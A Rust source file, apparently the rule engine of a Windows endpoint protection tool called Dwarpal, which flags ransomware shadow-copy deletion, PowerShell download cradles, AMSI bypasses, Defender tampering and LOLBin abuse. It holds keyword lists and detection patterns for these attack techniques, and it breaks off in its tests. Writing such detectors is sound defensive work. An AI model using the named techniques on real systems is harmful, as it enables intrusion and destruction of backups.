use super::cmdline::{self, hide, Parsed};
use super::techniques;
use serde::{Deserialize, Serialize};
use std::sync::LazyLock;

#[derive(Debug, Clone, Copy, Default, PartialEq, Eq, PartialOrd, Ord, Hash, Serialize, Deserialize)]
#[serde(rename_all = "lowercase")]
pub enum Severity {
    #[default]
    Info,
    Warning,
    Critical,
}

impl Severity {
    pub fn label(self) -> &'static str {
        match self {
            Severity::Info => "info",
            Severity::Warning => "warning",
            Severity::Critical => "critical",
        }
    }
}

#[derive(Debug, Clone, Copy, Default, PartialEq, Eq, PartialOrd, Ord, Hash, Serialize, Deserialize)]
#[serde(rename_all = "kebab-case")]
pub enum Action {
    #[default]
    Alert,
    Kill,
    KillQuarantine,
}

impl Action {
    pub fn label(self) -> &'static str {
        match self {
            Action::Alert => "alert",
            Action::Kill => "kill",
            Action::KillQuarantine => "kill+quarantine",
        }
    }

    pub fn kills(self) -> bool {
        self != Action::Alert
    }
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "kebab-case")]
pub enum Check {
    StorageTiny,
    ScriptFile,
    Encoded,
    EncodedMalicious,
    Cradle,
    CradleHidden,
    Amsi,
    DefenderTamper,
    Masquerade,
    WrongParent,
    UnsignedSystemName,
    BackupWipe,
    RenamedTool,
    SlicedText,
    FetchThenRun,
    PackedLoader,
    DroppedPath,
    LoosePath,
    ScriptInDropDir,
    WrongPlace,
    Lookalike,
    DoubleEnding,
    NoArguments,
    UnsignedDrop,
    CredentialTool,
    HiveCopy,
}

#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize, Deserialize)]
#[serde(default)]
pub struct Rule {
    pub id: String,
    pub title: String,
    pub explain: String,
    pub severity: Severity,
    pub action: Action,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub risky_severity: Option<Severity>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub risky_action: Option<Action>,
    #[serde(skip_serializing_if = "Vec::is_empty")]
    pub programs: Vec<String>,
    pub via_shell: bool,
    #[serde(skip_serializing_if = "Vec::is_empty")]
    pub parents: Vec<String>,
    pub ancestors: bool,
    #[serde(skip_serializing_if = "Vec::is_empty")]
    pub all: Vec<String>,
    #[serde(skip_serializing_if = "Vec::is_empty")]
    pub any: Vec<String>,
    #[serde(skip_serializing_if = "Vec::is_empty")]
    pub none: Vec<String>,
    #[serde(skip_serializing_if = "Vec::is_empty")]
    pub text_all: Vec<String>,
    #[serde(skip_serializing_if = "Vec::is_empty")]
    pub text_any: Vec<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub check: Option<Check>,
    pub lolbin: bool,
}

#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub struct Proc {
    pub pid: u32,
    pub ppid: u32,
    pub created: u64,
    pub image: String,
    pub cmdline: String,
    pub parent_image: String,
    pub grandparent_image: String,
}

impl Proc {
    pub fn name(&self) -> String {
        if self.image.is_empty() {
            cmdline::stem(&cmdline::first_program(&self.cmdline))
        } else {
            cmdline::stem(&self.image)
        }
    }

    pub fn parent_name(&self) -> String {
        cmdline::stem(&self.parent_image)
    }

    pub fn grandparent_name(&self) -> String {
        cmdline::stem(&self.grandparent_image)
    }
}

pub trait Env {
    fn signer(&mut self, path: &str) -> Option<String>;
    fn read_text(&mut self, path: &str) -> Option<String>;
    fn system_root(&self) -> String;
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
pub struct Hit {
    pub id: String,
    pub title: String,
    pub explain: String,
    pub severity: Severity,
    pub action: Action,
    pub lolbin: bool,
    pub risky_parent: bool,
}

pub const SHELLS: &[&str] = &["cmd", "powershell", "pwsh"];
pub const POWERSHELL: &[&str] = &["powershell", "pwsh"];
pub const OFFICE: &[&str] = &["winword", "excel", "powerpnt", "outlook", "onenote", "msaccess", "mspub"];
pub const PDF_READERS: &[&str] = &["acrord32", "acrobat", "foxitpdfreader", "foxitreader"];
pub const BROWSERS: &[&str] = &["chrome", "msedge", "firefox", "brave", "opera", "vivaldi", "iexplore"];
pub const SCRIPT_HOSTS: &[&str] = &["wscript", "cscript", "mshta"];
const DOC_KILL_CHILDREN: &[&str] =
    &["powershell", "pwsh", "wscript", "cscript", "mshta", "certutil", "bitsadmin", "regsvr32"];
const BROWSER_CHILDREN: &[&str] =
    &["powershell", "pwsh", "cmd", "wscript", "cscript", "mshta", "rundll32", "regsvr32", "certutil", "bitsadmin"];
const RISKY_PARENTS: &[&str] = &["wscript", "cscript", "mshta", "rundll32", "regsvr32", "wmiprvse"];
const RISKY_DIRS: &[&str] = &[
    r"\appdata\local\temp\",
    r"\windows\temp\",
    r"\downloads\",
    r"\desktop\",
    r"\users\public\",
    r"\appdata\roaming\",
    r"\$recycle.bin\",
];

static AMSI_MARKERS: LazyLock<Vec<String>> = LazyLock::new(|| {
    vec![
        hide!("am·siutils"),
        hide!("am·siinitfailed"),
        hide!("am·siscanbuffer"),
        hide!("am·sicontext"),
        hide!("am·siopensession"),
        hide!("am·si.dll"),
    ]
});
static AMSI_TAMPER: LazyLock<Vec<String>> = LazyLock::new(|| {
    vec![
        hide!(".set·val·ue("),
        hide!("get·fie·ld("),
        hide!("vir·tual·pro·tect"),
        hide!("mar·shal]::co·py"),
        hide!("mar·shal]::wri·te"),
        hide!("get·proc·add·ress"),
        hide!("wri·te·int·32("),
    ]
});
static DOWNLOAD_TEXT: LazyLock<Vec<String>> = LazyLock::new(|| {
    vec![
        hide!("download·string"),
        hide!("download·file"),
        hide!("download·data"),
        hide!("net.web·client"),
        hide!("invoke-web·request"),
        hide!("invoke-rest·method"),
        hide!("start-bits·transfer"),
        hide!("msxml2.xml·http"),
        hide!("winhttp.winhttp·request"),
        hide!("net.http.http·client"),
        hide!("net.webre·quest"),
    ]
});
static DOWNLOAD_WORDS: LazyLock<Vec<String>> =
    LazyLock::new(|| vec![hide!("iw·r"), hide!("ir·m"), hide!("wg·et"), hide!("cu·rl")]);
static EXEC_TEXT: LazyLock<Vec<String>> = LazyLock::new(|| {
    vec![
        hide!("invoke-ex·pression"),
        hide!("scriptblock]::cre·ate"),
        hide!("start-pro·cess"),
        hide!("invoke-it·em"),
        hide!("assem·bly]::lo·ad"),
    ]
});
static EXEC_WORDS: LazyLock<Vec<String>> = LazyLock::new(|| vec![hide!("i·ex"), hide!("sa·ps")]);
static DEFENDER_CMDLETS: LazyLock<Vec<String>> =
    LazyLock::new(|| vec![hide!("add-mp·preference"), hide!("set-mp·preference")]);
static DEFENDER_SWITCHES: LazyLock<Vec<String>> = LazyLock::new(|| vec![hide!("-exclu·sion"), hide!("-dis·able")]);
static SHADOW_REMOVERS: LazyLock<Vec<String>> =
    LazyLock::new(|| vec![hide!("delete·("), hide!("remove-wmi·object"), hide!("remove-cim·instance")]);

pub const SYSTEM_BINARIES: &[(&str, &[&str])] = &[
    ("svchost", &["system32", "syswow64"]),
    ("lsass", &["system32"]),
    ("csrss", &["system32"]),
    ("winlogon", &["system32"]),
    ("services", &["system32"]),
    ("smss", &["system32"]),
    ("wininit", &["system32"]),
    ("explorer", &["", "syswow64"]),
    ("taskhostw", &["system32"]),
    ("spoolsv", &["system32"]),
    ("dwm", &["system32"]),
];

const EXPECTED_PARENTS: &[(&str, &str)] =
    &[("svchost", "services"), ("lsass", "wininit"), ("services", "wininit"), ("spoolsv", "services")];

fn list(items: &[&str]) -> Vec<String> {
    items.iter().map(|s| s.to_string()).collect()
}

fn joined(parts: &[&[&str]]) -> Vec<String> {
    parts.iter().flat_map(|p| p.iter()).map(|s| s.to_string()).collect()
}

pub(super) fn rule(id: &str, severity: Severity, action: Action, title: &str, explain: &str) -> Rule {
    Rule {
        id: id.into(),
        title: title.into(),
        explain: explain.into(),
        severity,
        action,
        lolbin: true,
        ..Rule::default()
    }
}

pub fn builtin() -> Vec<Rule> {
    use Action::*;
    use Severity::*;
    let ransom = hide!("Ransom·ware does this right before it en·crypts your files, so you can't get them back. Normal programs almost never do it.");
    let ransom = ransom.as_str();
    let mut out = vec![
        Rule {
            programs: vec![hide!("vss·admin")],
            via_shell: true,
            all: vec![hide!("de·lete sha·dows")],
            ..rule("ransom.snapshot-wipe", Critical, Kill, &hide!("Tried to de·lete Windows sha·dow copies"), ransom)
        },
        Rule {
            programs: vec![hide!("vss·admin")],
            via_shell: true,
            all: vec![hide!("re·size shadow·storage")],
            check: Some(Check::StorageTiny),
            ..rule(
                "ransom.snapshot-shrink",
                Critical,
                Kill,
                &hide!("Tried to shrink sha·dow copy storage so Windows throws the copies away"),
                ransom,
            )
        },
        Rule {
            programs: list(&["wmic"]),
            via_shell: true,
            any: vec![hide!("shadow·copy"), hide!("win32_shadow·copy")],
            all: vec![hide!("de·lete")],
            ..rule("ransom.snapshot-wmic", Critical, Kill, &hide!("Tried to de·lete sha·dow copies with WMIC"), ransom)
        },
        Rule {
            programs: list(POWERSHELL),
            via_shell: true,
            text_all: vec![hide!("win32_shadow·copy")],
            text_any: SHADOW_REMOVERS.clone(),
            ..rule(
                "ransom.snapshot-ps",
                Critical,
                Kill,
                &hide!("Tried to de·lete sha·dow copies with PowerShell"),
                ransom,
            )
        },
        Rule {
            programs: vec![hide!("bcd·edit")],
            via_shell: true,
            all: list(&["/set"]),
            any: vec![
                hide!("recovery·enabled no"),
                hide!("recovery·enabled off"),
                hide!("recovery·enabled false"),
                hide!("recovery·enabled 0"),
                hide!("bootstatus·policy ignoreall·failures"),
            ],
            ..rule(
                "ransom.boot-repair",
                Critical,
                Kill,
                "Tried to switch off Windows startup repair",
                &hide!("Ransom·ware turns off the recovery environment so you can't repair or roll back Windows after the attack."),
            )
        },
        Rule {
            programs: vec![hide!("wb·admin")],
            via_shell: true,
            all: vec![hide!("de·lete")],
            any: vec![hide!("cata·log"), hide!("systemstate·backup"), hide!("back·up")],
            check: Some(Check::BackupWipe),
            ..rule("ransom.backup-wipe", Critical, Kill, &hide!("Tried to de·lete Windows back·ups"), ransom)
        },
        Rule {
            programs: vec![hide!("disk·shadow")],
            check: Some(Check::ScriptFile),
            ..rule(
                "ransom.snapshot-script",
                Critical,
                Kill,
                &hide!("Ran a Disk·Shadow script that de·letes sha·dow copies"),
                ransom,
            )
        },
        Rule {
            programs: vec![hide!("disk·shadow")],
            via_shell: true,
            all: vec![hide!("de·lete sha·dows")],
            ..rule("ransom.snapshot-pipe", Critical, Kill, &hide!("Sent a de·lete command to Disk·Shadow"), ransom)
        },
        Rule {
            programs: list(&["cipher"]),
            via_shell: true,
            any: list(&["/w:*"]),
            ..rule(
                "ransom.cipher-wipe",
                Warning,
                Alert,
                "Started wiping free disk space with cipher /w",
                &hide!("This permanently erases deleted files. Ransom·ware uses it so the originals of en·crypted files can't be recovered. It's fine if you started it yourself."),
            )
        },
        Rule {
            programs: list(DOC_KILL_CHILDREN),
            parents: joined(&[OFFICE, PDF_READERS]),
            ancestors: true,
            ..rule(
                "doc.script-host",
                Critical,
                Kill,
                "A document started a script or download tool",
                "Office files and PDFs have no reason to run PowerShell, scripts or download tools. This is how malicious macros and booby-trapped documents install malware.",
            )
        },
        Rule {
            programs: list(&["cmd"]),
            parents: joined(&[OFFICE, PDF_READERS]),
            ancestors: true,
            any: list(&[
                "powershell",
                "pwsh",
                "mshta",
                "wscript",
                "cscript",
                "certutil",
                "bitsadmin",
                "regsvr32",
                "rundll32",
                "curl",
                "http*",
            ]),
            ..rule(
                "doc.cmd-chain",
                Critical,
                Kill,
                "A document opened a command prompt to run a script or download",
                "Malicious documents hide their real command behind cmd.exe. Opening a document should never start a command chain like this.",
            )
        },
        Rule {
            programs: list(&["cmd", "rundll32"]),
            parents: joined(&[OFFICE, PDF_READERS]),
            ..rule(
                "doc.shell",
                Warning,
                Alert,
                "A document opened a command prompt",
                "Office and PDF readers rarely start cmd.exe or rundll32. Check that you expected this, for example from a macro you wrote.",
            )
        },
        Rule {
            programs: list(BROWSER_CHILDREN),
            parents: list(BROWSERS),
            none: list(&["chrome-extension:*", "/-parent-window*"]),
            ..rule(
                "browser.child",
                Warning,
                Alert,
                "Your browser started a command-line tool",
                "Browsers normally only start other programs when you open a download. Developer tools can do this too, so Dwarpal only warns.",
            )
        },
        Rule {
            programs: list(POWERSHELL),
            check: Some(Check::Encoded),
            risky_severity: Some(Warning),
            ..rule(
                "ps.encoded",
                Info,
                Alert,
                "PowerShell ran a hidden (encoded) command",
                "The command was Base64-encoded so it can't be read at a glance. Some management tools do this, malware does it a lot. Dwarpal decoded it and checked what it does.",
            )
        },
        Rule {
            programs: list(POWERSHELL),
            via_shell: true,
            check: Some(Check::EncodedMalicious),
            ..rule(
                "ps.encoded-malicious",
                Critical,
                Kill,
                "PowerShell hid a download or security bypass inside an encoded command",
                "The decoded command downloads and runs code, switches off antivirus scanning or deletes backups. Hiding that is what malware does.",
            )
        },
        Rule {
            programs: list(POWERSHELL),
            via_shell: true,
            check: Some(Check::CradleHidden),
            ..rule(
                "ps.cradle-hidden",
                Critical,
                Kill,
                "PowerShell downloaded and ran code in a hidden window",
                "Running code straight from the internet in an invisible window is the classic first step of a malware infection.",
            )
        },
        Rule {
            programs: list(POWERSHELL),
            via_shell: true,
            check: Some(Check::Cradle),
            risky_severity: Some(Critical),
            risky_action: Some(Kill),
            ..rule(
                "ps.download-cradle",
                Warning,
                Alert,
                "PowerShell downloaded code and ran it straight away",
                "Install one-liners for developer tools work like this, but so does malware. If a document, browser or script started it, Dwarpal stops it.",
            )
        },
        Rule {
            programs: list(POWERSHELL),
            via_shell: true,
            check: Some(Check::Amsi),
            ..rule(
                "ps.amsi-bypass",
                Critical,
                Kill,
                "PowerShell tried to switch off antivirus script scanning (AMSI)",
                "This blinds Windows Defender and Dwarpal to the script that runs next. Legitimate scripts don't do this.",
            )
        },
        Rule {
            programs: list(POWERSHELL),
            via_shell: true,
            check: Some(Check::DefenderTamper),
            risky_action: Some(Kill),
            ..rule(
                "defender.tamper",
                Critical,
                Alert,
                "A program tried to add a Microsoft Defender exclusion or turn Defender off",
                "Malware excludes its own folder from scanning before it drops more files. Check Windows Security > Virus & threat protection > Exclusions if you didn't do this.",
            )
        },
        Rule {
            programs: list(&["certutil"]),
            via_shell: true,
            any: vec![hide!("/url·cache"), hide!("/verify·ctl")],
            all: list(&["http*"]),
            ..rule(
                "lolbin.certutil-download",
                Critical,
                Kill,
                "certutil was used to download a file",
                "certutil is a certificate tool. Attackers abuse it to download malware because it's built into Windows.",
            )
        },
        Rule {
            programs: list(&["certutil"]),
            any: vec![hide!("/de·code"), hide!("/de·codehex")],
            risky_severity: Some(Critical),
            risky_action: Some(Kill),
            ..rule(
                "lolbin.certutil-decode",
                Warning,
                Alert,
                "certutil was used to decode a hidden file",
                "Malware ships its payload as encoded text and uses certutil to turn it back into a program.",
            )
        },
        Rule {
            programs: list(&["bitsadmin"]),
            via_shell: true,
            any: vec![hide!("/trans·fer"), hide!("/add·file")],
            risky_severity: Some(Critical),
            risky_action: Some(Kill),
            ..rule(
                "lolbin.bitsadmin-transfer",
                Warning,
                Alert,
                "bitsadmin was used to download a file",
                "bitsadmin is an old Windows download tool that malware abuses to fetch payloads in the background.",
            )
        },
        Rule {
            programs: list(&["mshta"]),
            any: vec!["http*".into(), hide!("java·script:*"), hide!("vb·script:*")],
            ..rule(
                "lolbin.mshta-url",
                Critical,
                Kill,
                "mshta ran a script from the internet or from inline code",
                "mshta runs HTML applications with full access to your PC. Running one from a link or inline script is a common malware trick.",
            )
        },
        Rule {
            programs: list(&["regsvr32"]),
            any: vec![hide!("/i:ht·tp*"), hide!("/i:f·tp*")],
            ..rule(
                "lolbin.regsvr32-url",
                Critical,
                Kill,
                "regsvr32 loaded a script from the internet (Squiblydoo)",
                "This trick runs remote code through a signed Windows tool to slip past application controls.",
            )
        },
        Rule {
            programs: list(&["rundll32"]),
            text_any: vec![hide!("java·script:"), hide!("vb·script:"), hide!("mshtml,runhtml·application"), hide!("mshtml.dll,runhtml·application")],
            ..rule(
                "lolbin.rundll32-script",
                Critical,
                Kill,
                "rundll32 ran script code",
                "rundll32 loads DLLs. Making it run JavaScript is a known way to execute malware without a file.",
            )
        },
        Rule {
            programs: list(&["msiexec"]),
            any: list(&["/i", "/package"]),
            all: list(&["http*"]),
            risky_severity: Some(Critical),
            risky_action: Some(Kill),
            ..rule(
                "lolbin.msiexec-url",
                Warning,
                Alert,
                "An installer was started straight from the internet",
                "msiexec can install a package from a web address. If a document, browser or script did this, Dwarpal stops it.",
            )
        },
        Rule {
            programs: list(&["schtasks"]),
            all: list(&["/create"]),
            parents: joined(&[SCRIPT_HOSTS, OFFICE, PDF_READERS]),
            ancestors: true,
            ..rule(
                "persist.schtasks-script",
                Warning,
                Alert,
                "A script or document created a scheduled task",
                "Malware uses scheduled tasks to start again after a restart. Dwarpal's startup monitor also checks the new task.",
            )
        },
        Rule {
            programs: SYSTEM_BINARIES.iter().map(|(n, _)| n.to_string()).collect(),
            check: Some(Check::Masquerade),
            lolbin: false,
            ..rule(
                "masq.location",
                Critical,
                KillQuarantine,
                "A program pretended to be a Windows system process",
                "It uses the name of a core Windows process but runs from the wrong folder. Malware does this to hide in Task Manager.",
            )
        },
        Rule {
            programs: EXPECTED_PARENTS.iter().map(|(n, _)| n.to_string()).collect(),
            check: Some(Check::WrongParent),
            lolbin: false,
            ..rule(
                "masq.parent",
                Critical,
                Alert,
                "A Windows system process was started by the wrong program",
                "Real system processes are only started by Windows itself. A different parent points to process hollowing or a fake.",
            )
        },
        Rule {
            programs: SYSTEM_BINARIES.iter().map(|(n, _)| n.to_string()).collect(),
            check: Some(Check::UnsignedSystemName),
            lolbin: false,
            ..rule(
                "masq.unsigned",
                Critical,
                Alert,
                "A Windows system file isn't signed by Microsoft",
                "Every real Windows system process is signed by Microsoft. An unsigned one may have been replaced by malware.",
            )
        },
    ];
    out.extend(techniques::rules());
    out
}

pub fn system_root_of(raw: &str) -> String {
    let r = raw.trim_end_matches('\\').to_lowercase();
    if r.is_empty() {
        r"c:\windows".into()
    } else {
        r
    }
}

pub fn plain_path(image: &str) -> String {
    let lower = image.to_lowercase();
    lower.strip_prefix(r"\\?\").map(str::to_string).unwrap_or(lower)
}

fn has_drive(path: &str) -> bool {
    let b = path.as_bytes();
    b.len() > 3 && b[0].is_ascii_alphabetic() && b[1] == b':' && b[2] == b'\\'
}

pub fn genuine_system_path(name: &str, image: &str, system_root: &str) -> Option<bool> {
    let (_, dirs) = SYSTEM_BINARIES.iter().find(|(n, _)| *n == name)?;
    let path = plain_path(image);
    if !has_drive(&path) {
        return None;
    }
    let root = system_root_of(system_root);
    Some(dirs.iter().any(|d| {
        let expect = if d.is_empty() { format!(r"{root}\{name}.exe") } else { format!(r"{root}\{d}\{name}.exe") };
        path == expect
    }))
}

pub fn expected_parent(name: &str) -> Option<&'static str> {
    EXPECTED_PARENTS.iter().find(|(n, _)| *n == name).map(|(_, p)| *p)
}

pub fn in_risky_dir(path: &str) -> bool {
    let p = plain_path(path);
    RISKY_DIRS.iter().any(|d| p.contains(d))
}

fn maxsize_bytes(value: &str) -> Option<u64> {
    let v = value.trim();
    if v.is_empty() || v == "unbounded" {
        return None;
    }
    if let Some(pct) = v.strip_suffix('%') {
        let n: f64 = pct.trim().parse().ok()?;
        return Some(if n < 2.0 { 0 } else { u64::MAX });
    }
    let split = v.find(|c: char| !c.is_ascii_digit() && c != '.').unwrap_or(v.len());
    let (num, unit) = v.split_at(split);
    let n: f64 = num.parse().ok()?;
    let mult: f64 = match unit.trim() {
        "" | "b" => 1.0,
        "kb" | "k" => 1024.0,
        "mb" | "m" => 1024.0 * 1024.0,
        "gb" | "g" => 1024.0 * 1024.0 * 1024.0,
        "tb" | "t" => 1024.0 * 1024.0 * 1024.0 * 1024.0,
        "pb" | "eb" => f64::MAX,
        _ => return None,
    };
    Some((n * mult).min(u64::MAX as f64) as u64)
}

pub fn storage_tiny(words: &[String]) -> bool {
    const LIMIT: u64 = 2 * 1024 * 1024 * 1024;
    words.iter().filter_map(|w| w.strip_prefix("/maxsize=")).filter_map(maxsize_bytes).any(|bytes| bytes < LIMIT)
}

fn keeps_versions(words: &[String]) -> bool {
    words.iter().filter_map(|w| w.strip_prefix("/keepversions:")).any(|n| n.parse::<u32>().is_ok_and(|n| n > 0))
}

fn contains_any(dense: &str, needles: &[String]) -> bool {
    needles.iter().any(|n| dense.contains(n.as_str()))
}

fn has_any_word(words: &[String], wanted: &[String]) -> bool {
    wanted.iter().any(|w| cmdline::has_word(words, w))
}

pub fn cradle(words: &[String], dense: &str) -> bool {
    let download = contains_any(dense, &DOWNLOAD_TEXT) || has_any_word(words, &DOWNLOAD_WORDS);
    let exec = contains_any(dense, &EXEC_TEXT) || has_any_word(words, &EXEC_WORDS);
    download && exec
}

pub fn amsi(dense: &str) -> bool {
    contains_any(dense, &AMSI_MARKERS)
}

pub fn script_scan_bypass(dense: &str) -> bool {
    amsi(dense) && contains_any(dense, &AMSI_TAMPER)
}

pub fn defender_tamper(dense: &str) -> bool {
    DEFENDER_CMDLETS.iter().any(|c| dense.find(c.as_str()).is_some_and(|i| weakens(&dense[i + c.len()..])))
}

fn weakens(rest: &str) -> bool {
    let off = &DEFENDER_SWITCHES[1];
    rest.contains(DEFENDER_SWITCHES[0].as_str())
        || rest.match_indices(off.as_str()).any(|(i, _)| {
            let value = rest[i + off.len()..].trim_start_matches(|c: char| c.is_ascii_alphabetic());
            let value = value.trim_start_matches(':');
            !(value.starts_with("$false") || value.starts_with('0'))
        })
}

pub fn snapshot_wipe(words: &[String], dense: &str) -> bool {
    (cmdline::has_word(words, &hide!("vss·admin")) && cmdline::has_phrase(words, &hide!("de·lete sha·dows")))
        || (dense.contains(hide!("win32_shadow·copy").as_str()) && contains_any(dense, &SHADOW_REMOVERS))
}

#[derive(Debug, Clone)]
struct Compiled {
    rule: Rule,
    text_all: Vec<String>,
    text_any: Vec<String>,
}

#[derive(Debug, Clone)]
pub struct Engine {
    rules: Vec<Compiled>,
}

#[derive(Debug)]
pub struct Ctx<'a> {
    pub proc: &'a Proc,
    pub name: String,
    pub parent: String,
    pub grandparent: String,
    pub parsed: Parsed,
    pub decoded: Option<String>,
    pub words: Vec<String>,
    pub dense: String,
}

impl<'a> Ctx<'a> {
    pub fn new(proc: &'a Proc) -> Self {
        let name = proc.name();
        let parsed = cmdline::parse(&proc.cmdline);
        let mentions_ps =
            POWERSHELL.contains(&name.as_str()) || POWERSHELL.iter().any(|p| cmdline::has_word(&parsed.words, p));
        let decoded = if mentions_ps { cmdline::encoded_payload(&parsed) } else { None };
        let mut words = parsed.words.clone();
        let mut dense = parsed.dense.clone();
        if let Some(text) = &decoded {
            let inner = cmdline::parse(text);
            words.push(String::new());
            words.extend(inner.words);
            dense.push('\n');
            dense.push_str(&inner.dense);
        }
        Ctx {
            proc,
            name,
            parent: proc.parent_name(),
            grandparent: proc.grandparent_name(),
            parsed,
            decoded,
            words,
            dense,
        }
    }

    fn decoded_dense(&self) -> Option<(Vec<String>, String)> {
        let inner = cmdline::parse(self.decoded.as_deref()?);
        Some((inner.words, inner.dense))
    }
}

fn name_in(name: &str, set: &[String]) -> bool {
    !name.is_empty() && set.iter().any(|p| cmdline::word_matches(name, p))
}

impl Engine {
    pub fn new(rules: Vec<Rule>, disabled: &[String]) -> Self {
        let rules = rules
            .into_iter()
            .filter(|r| !r.id.is_empty() && !disabled.iter().any(|d| d.eq_ignore_ascii_case(&r.id)))
            .map(|rule| Compiled {
                text_all: rule.text_all.iter().map(|t| cmdline::dense_of(t)).collect(),
                text_any: rule.text_any.iter().map(|t| cmdline::dense_of(t)).collect(),
                rule,
            })
            .collect();
        Self { rules }
    }

    pub fn rules(&self) -> impl Iterator<Item = &Rule> {
        self.rules.iter().map(|c| &c.rule)
    }

    pub fn has_rule(&self, id: &str) -> bool {
        self.rules.iter().any(|c| c.rule.id.eq_ignore_ascii_case(id))
    }

    fn program_ok(rule: &Rule, ctx: &Ctx<'_>) -> bool {
        if rule.programs.is_empty() || name_in(&ctx.name, &rule.programs) {
            return true;
        }
        rule.via_shell
            && SHELLS.contains(&ctx.name.as_str())
            && rule.programs.iter().any(|p| cmdline::has_word(&ctx.words, p))
    }

    fn parents_ok(rule: &Rule, ctx: &Ctx<'_>) -> bool {
        rule.parents.is_empty()
            || name_in(&ctx.parent, &rule.parents)
            || (rule.ancestors && name_in(&ctx.grandparent, &rule.parents))
    }

    fn check_ok(check: Check, ctx: &Ctx<'_>, env: &mut dyn Env) -> bool {
        let p = ctx.proc;
        match check {
            Check::StorageTiny => storage_tiny(&ctx.words),
            Check::ScriptFile => {
                let raw = &ctx.parsed.raw;
                let Some(i) = ctx.parsed.words.iter().position(|w| w == "/s") else { return false };
                let Some(script) = raw.get(i + 1) else { return false };
                env.read_text(script)
                    .is_some_and(|text| cmdline::has_phrase(&cmdline::parse(&text).words, &hide!("de·lete sha·dows")))
            }
            Check::Encoded => ctx.decoded.is_some(),
            Check::EncodedMalicious => ctx.decoded_dense().is_some_and(|(words, dense)| {
                cradle(&words, &dense) || amsi(&dense) || defender_tamper(&dense) || snapshot_wipe(&words, &dense)
            }),
            Check::Cradle => cradle(&ctx.words, &ctx.dense) && !techniques::known_installer(&ctx.words, &ctx.dense),
            Check::CradleHidden => cradle(&ctx.words, &ctx.dense) && cmdline::hidden_window(&ctx.parsed.words),
            Check::Amsi => amsi(&ctx.dense),
            Check::DefenderTamper => defender_tamper(&ctx.dense),
            Check::Masquerade => genuine_system_path(&ctx.name, &p.image, &env.system_root()) == Some(false),
            Check::WrongParent => match expected_parent(&ctx.name) {
                Some(want) => {
                    !ctx.parent.is_empty()
                        && ctx.parent != want
                        && genuine_system_path(&ctx.name, &p.image, &env.system_root()) == Some(true)
                }
                None => false,
            },
            Check::UnsignedSystemName => {
                genuine_system_path(&ctx.name, &p.image, &env.system_root()) == Some(true)
                    && env.signer(&p.image).is_none()
            }
            Check::BackupWipe => !keeps_versions(&ctx.words),
            other => techniques::check(other, ctx, env),
        }
    }

    fn matches(c: &Compiled, ctx: &Ctx<'_>, env: &mut dyn Env) -> bool {
        let r = &c.rule;
        Self::program_ok(r, ctx)
            && Self::parents_ok(r, ctx)
            && r.all.iter().all(|p| cmdline::has_phrase(&ctx.words, p))
            && (r.any.is_empty() || r.any.iter().any(|p| cmdline::has_phrase(&ctx.words, p)))
            && !r.none.iter().any(|p| cmdline::has_phrase(&ctx.words, p))
            && c.text_all.iter().all(|t| ctx.dense.contains(t.as_str()))
            && (c.text_any.is_empty() || c.text_any.iter().any(|t| ctx.dense.contains(t.as_str())))
            && r.check.is_none_or(|check| Self::check_ok(check, ctx, env))
    }

    pub fn evaluate(&self, proc: &Proc, env: &mut dyn Env) -> Vec<Hit> {
        let ctx = Ctx::new(proc);
        let mut risky: Option<bool> = None;
        let mut hits: Vec<Hit> = Vec::new();
        for c in &self.rules {
            if !Self::matches(c, &ctx, env) {
                continue;
            }
            let r = &c.rule;
            let mut severity = r.severity;
            let mut action = r.action;
            let mut risky_parent = false;
            if r.risky_action.is_some() || r.risky_severity.is_some() {
                let is_risky = *risky.get_or_insert_with(|| parent_risky(&ctx, env));
                if is_risky {
                    risky_parent = true;
                    severity = severity.max(r.risky_severity.unwrap_or(severity));
                    action = action.max(r.risky_action.unwrap_or(action));
                }
            }
            hits.push(Hit {
                id: r.id.clone(),
                title: r.title.clone(),
                explain: r.explain.clone(),
                severity,
                action,
                lolbin: r.lolbin,
                risky_parent,
            });
        }
        hits.sort_by_key(|h| std::cmp::Reverse((h.action, h.severity)));
        hits
    }
}

pub fn parent_risky(ctx: &Ctx<'_>, env: &mut dyn Env) -> bool {
    let named = |n: &str| {
        !n.is_empty()
            && (OFFICE.contains(&n) || PDF_READERS.contains(&n) || BROWSERS.contains(&n) || RISKY_PARENTS.contains(&n))
    };
    if named(&ctx.parent) || named(&ctx.grandparent) {
        return true;
    }
    let parent = &ctx.proc.parent_image;
    !parent.is_empty() && in_risky_dir(parent) && env.signer(parent).is_none()
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::collections::HashMap;

    #[derive(Default)]
    struct FakeEnv {
        signed: HashMap<String, String>,
        files: HashMap<String, String>,
    }

    impl Env for FakeEnv {
        fn signer(&mut self, path: &str) -> Option<String> {
            let p = plain_path(path);
            if p.starts_with(r"c:\windows\") || p.starts_with(r"c:\program files") {
                return Some("Microsoft Windows".into());
            }
            self.signed.get(&p).cloned()
        }
        fn read_text(&mut self, path: &str) -> Option<String> {
            self.files.get(&path.to_lowercase()).cloned()
        }
        fn system_root(&self) -> String {
            r"C:\Windows".into()
        }
    }

    fn engine() -> Engine {
        Engine::new(builtin(), &[])
    }

    fn sys(name: &str) -> String {
        format!(r"C:\Windows\System32\{name}.exe")
    }

    fn proc(image: &str, cmd: &str, parent: &str) -> Proc {
        Proc {
            pid: 4242,
            ppid: 4000,
            created: 1,
            image: image.into(),
            cmdline: cmd.into(),
            parent_image: parent.into(),
            grandparent_image: String::new(),
        }
    }

    fn hits(p: &Proc) -> Vec<Hit> {
        engine().evaluate(p, &mut FakeEnv::default())
    }

    fn ids(p: &Proc) -> Vec<String> {
        hits(p).into_iter().map(|h| h.id).collect()
    }

    fn top(p: &Proc) -> Option<Hit> {
        hits(p).into_iter().next()
    }

    fn top_id(p: &Proc) -> String {
        top(p).map(|h| h.id).unwrap_or_default()
    }

    const EXPLORER: &str = r"C:\Windows\explorer.exe";
    const MALWARE: &str = r"C:\Users\bob\AppData\Local\Temp\x\update.exe";
    const WORD: &str = r"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE";
    const CHROME: &str = r"C:\Program Files\Google\Chrome\Application\chrome.exe";

    fn vss_tool() -> String {
        sys(&hide!("vss·admin"))
    }

    fn vss(rest: &str) -> String {
        format!("{} {rest}", hide!("vss·admin"))
